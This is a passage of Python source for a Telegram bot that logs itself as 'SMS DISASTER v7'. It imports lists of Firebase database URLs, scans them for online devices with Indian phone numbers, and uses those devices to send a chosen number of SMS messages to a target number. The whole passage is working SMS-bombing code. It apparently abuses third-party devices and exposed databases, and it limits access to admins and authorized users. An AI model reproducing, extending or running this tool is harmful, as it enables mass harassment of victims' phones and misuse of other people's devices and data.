        await c.message.edit_text("⚠️ Missing target or message.",reply_markup=kb_home(c.from_user)); return
    if not index:
        await c.message.edit_text("⚠️ No online devices. Run a scan first.",reply_markup=kb_home(c.from_user)); return

    status_msg=await c.message.edit_text(
        f"🔥 Firing <b>{qty}</b> SMS to <code>{target}</code>…\n"
        f"Mode: <b>{mode}</b> | Devices: <b>{len(index)}</b>\n"
        f"Secret: <code>{FB_SECRET}</code>")

    last_edit=time.time()
    async def _progress(sent,failed,rnd,total):
        nonlocal last_edit
        if time.time()-last_edit<2.5: return
        last_edit=time.time()
        pct=int(sent/total*100) if total else 0
        try:
            await status_msg.edit_text(
                f"🔥 <b>{sent}/{total}</b> ({pct}%)\n"
                f"✅ Sent: <b>{sent}</b>  ❌ Failed: <b>{failed}</b>  🔄 Round: <b>{rnd}</b>")
        except: pass

    sent,failed=await send_sms_bulk(target,msg,qty,mode,_progress)
    await status_msg.edit_text(
        f"<b>📨 Done</b>\n<code>{BAR}</code>\n"
        f"To: <code>{target}</code>\n"
        f"✅ Sent: <b>{sent}</b>  ❌ Failed: <b>{failed}</b>",
        reply_markup=kb_home(c.from_user))

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="fb_list")
async def cb_fb_list(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    data=_fb_load()
    if not data:
        await c.message.edit_text("No Firebase sources added yet.",reply_markup=kb_home_admin()); return
    await c.message.edit_text(f"<b>🔥 Firebase Sources — {len(data)}</b>\n<code>{BAR}</code>",
                              reply_markup=kb_fb_list(data))

@dp.callback_query(F.data.startswith("fb_detail:"))
async def cb_fb_detail(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); data=_fb_load()
    if idx>=len(data): await c.message.edit_text("Not found.",reply_markup=kb_back()); return
    fb=data[idx]; added=time.strftime("%Y-%m-%d",time.localtime(fb.get("added_at",0)))
    s=_scan_load_one(fb["url"])
    online_c=len(s.get("online",[])); total_c=s.get("total",0); offline_c=s.get("offline",0)
    await c.message.edit_text(
        f"<b>🔥 {_short(fb['url'])}</b>\n<code>{BAR}</code>\n"
        f"<code>{fb['url']}</code>\nAdded: {added}\n"
        f"🟢 Online: <b>{online_c}</b>  🔴 Offline: <b>{offline_c}</b>  📱 Total: <b>{total_c}</b>",
        reply_markup=kb_fb_detail(idx))

@dp.callback_query(F.data.startswith("fb_rm:"))
async def cb_fb_rm(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); data=_fb_load()
    if idx>=len(data): await c.message.edit_text("Not found.",reply_markup=kb_back()); return
    name=_short(data[idx]["url"]); _fb_remove_idx(idx)
    await c.message.edit_text(f"✅ Removed <b>{name}</b>.",reply_markup=kb_home_admin())

@dp.callback_query(F.data.startswith("fb_scan:"))
async def cb_fb_scan(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); data=_fb_load()
    if idx>=len(data): await c.message.edit_text("Not found.",reply_markup=kb_back()); return
    fb_url=data[idx]["url"]
    await c.message.edit_text(f"⏳ Scanning <b>{_short(fb_url)}</b>…")
    result=await scan_firebase(fb_url)
    index=[e for e in _index_load() if e["fb_url"]!=fb_url]
    for entry in result.get("online",[]):
        if entry.get("phones"):
            index.append({"fb_url":fb_url,"cid":entry["cid"],"phones":entry["phones"]})
    _index_save(index)
    online_c=len(result.get("online",[]))
    lines=[f"<b>📡 {_short(fb_url)} — {online_c} online</b>",f"<code>{BAR}</code>"]
    for e in result.get("online",[]):
        ph=", ".join(f"+91{p}" for p in e["phones"]) or "—"
        lines.append(f"• <code>{ph}</code>")
    await c.message.edit_text("\n".join(lines),reply_markup=kb_fb_detail(idx))

@dp.callback_query(F.data=="fb_add")
async def cb_fb_add(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_URL)
    await c.message.edit_text(
        "Send the Firebase RTDB URL.\nExample: <code>https://project-default-rtdb.firebaseio.com</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_FB_URL)
async def h_fb_url(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    r=_fb_add((m.text or "").strip()); await state.clear()
    msgs={"added":"✅ Added.","duplicate":"⚠️ Already exists.","invalid":"⚠️ Invalid URL."}
    await m.answer(msgs[r],reply_markup=kb_home_admin())

@dp.callback_query(F.data=="fb_bulk")
async def cb_fb_bulk(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_TXT)
    await c.message.edit_text(
        "Upload a <b>.txt file</b> — one Firebase URL per line.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_FB_TXT)
async def h_fb_txt(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    if not m.document: await m.answer("Upload a .txt file."); return
    await state.clear()
    file=await bot.get_file(m.document.file_id)
    buf=await bot.download_file(file.file_path)
    lines=buf.read().decode("utf-8",errors="ignore").splitlines()
    added=dup=inv=0
    for line in lines:
        line=line.strip()
        if not line: continue
        r=_fb_add(line)
        if r=="added": added+=1
        elif r=="duplicate": dup+=1
        else: inv+=1
    await m.answer(
        f"<b>📄 Bulk Import</b>\n<code>{BAR}</code>\n"
        f"✅ Added: <b>{added}</b>\n⏭ Duplicate: <b>{dup}</b>\n❌ Invalid: <b>{inv}</b>",
        reply_markup=kb_home_admin())

@dp.callback_query(F.data=="fb_dead")
async def cb_fb_dead(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    if not _dead_urls:
        await c.message.edit_text("No dead Firebases tracked.\nRun Refresh first.",
                                  reply_markup=kb_home_admin()); return
    removed=_fb_remove_urls(list(_dead_urls)); _dead_urls.clear()
    await c.message.edit_text(f"🗑 Removed <b>{removed}</b> dead Firebase source(s).",
                              reply_markup=kb_home_admin())

@dp.callback_query(F.data=="fb_dedup")
async def cb_fb_dedup(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    removed=_fb_dedup()
    await c.message.edit_text(f"🔁 Removed <b>{removed}</b> duplicate(s).",reply_markup=kb_home_admin())

@dp.callback_query(F.data=="auth_list")
async def cb_auth_list(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    data=_auth_load()
    if not data:
        await c.message.edit_text(
            f"<b>👥 Authorized Users</b>\n<code>{BAR}</code>\nOnly admin has access.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("➕ Add User","auth_add"),_btn("🏠 Home","home")]
            ])); return
    await c.message.edit_text(
        f"<b>👥 Authorized Users — {len(data)}</b>\n<code>{BAR}</code>",
        reply_markup=kb_auth_list(data))

@dp.callback_query(F.data=="auth_add")
async def cb_auth_add(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_AUTH_UN)
    await c.message.edit_text(
        "Send Telegram <b>@username</b> (permanent access).",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_AUTH_UN)
async def h_auth_un(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    un=(m.text or "").strip().lstrip("@"); await state.clear()
    if not un: await m.answer("Invalid.",reply_markup=kb_home_admin()); return
    _auth_add_manual(un)
    await m.answer(f"✅ @{un} authorized (permanent).",reply_markup=kb_home_admin())

@dp.callback_query(F.data.startswith("auth_rm:"))
async def cb_auth_rm(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); un=_auth_remove_idx(idx)
    if un: await c.message.edit_text(f"✅ Removed @{un}.",reply_markup=kb_home_admin())
    else:  await c.message.edit_text("Not found.",reply_markup=kb_back())

# ── HEALTH ────────────────────────────────────────────────────────────────────
async def _health(r): return _web.Response(text="ok")

async def _start_web():
    app=_web.Application()
    app.router.add_get("/",_health); app.router.add_get("/health",_health)
    runner=_web.AppRunner(app); await runner.setup()
    port=int(os.getenv("PORT",10000))
    await _web.TCPSite(runner,"0.0.0.0",port).start()
    log.info(f"Health :{port}")

async def _main():
    log.info(f"SMS DISASTER v7 — admin={ADMIN_ID} | secret={FB_SECRET}")
    await bot.delete_webhook(drop_pending_updates=True)
    await dp.start_polling(bot)

async def _run_all():
    await asyncio.gather(_start_web(),_main())

if __name__=="__main__":
    try: asyncio.run(_run_all())
    except (KeyboardInterrupt,SystemExit): pass
    except Exception as e: log.error(f"Fatal: {e}\n{traceback.format_exc()}")
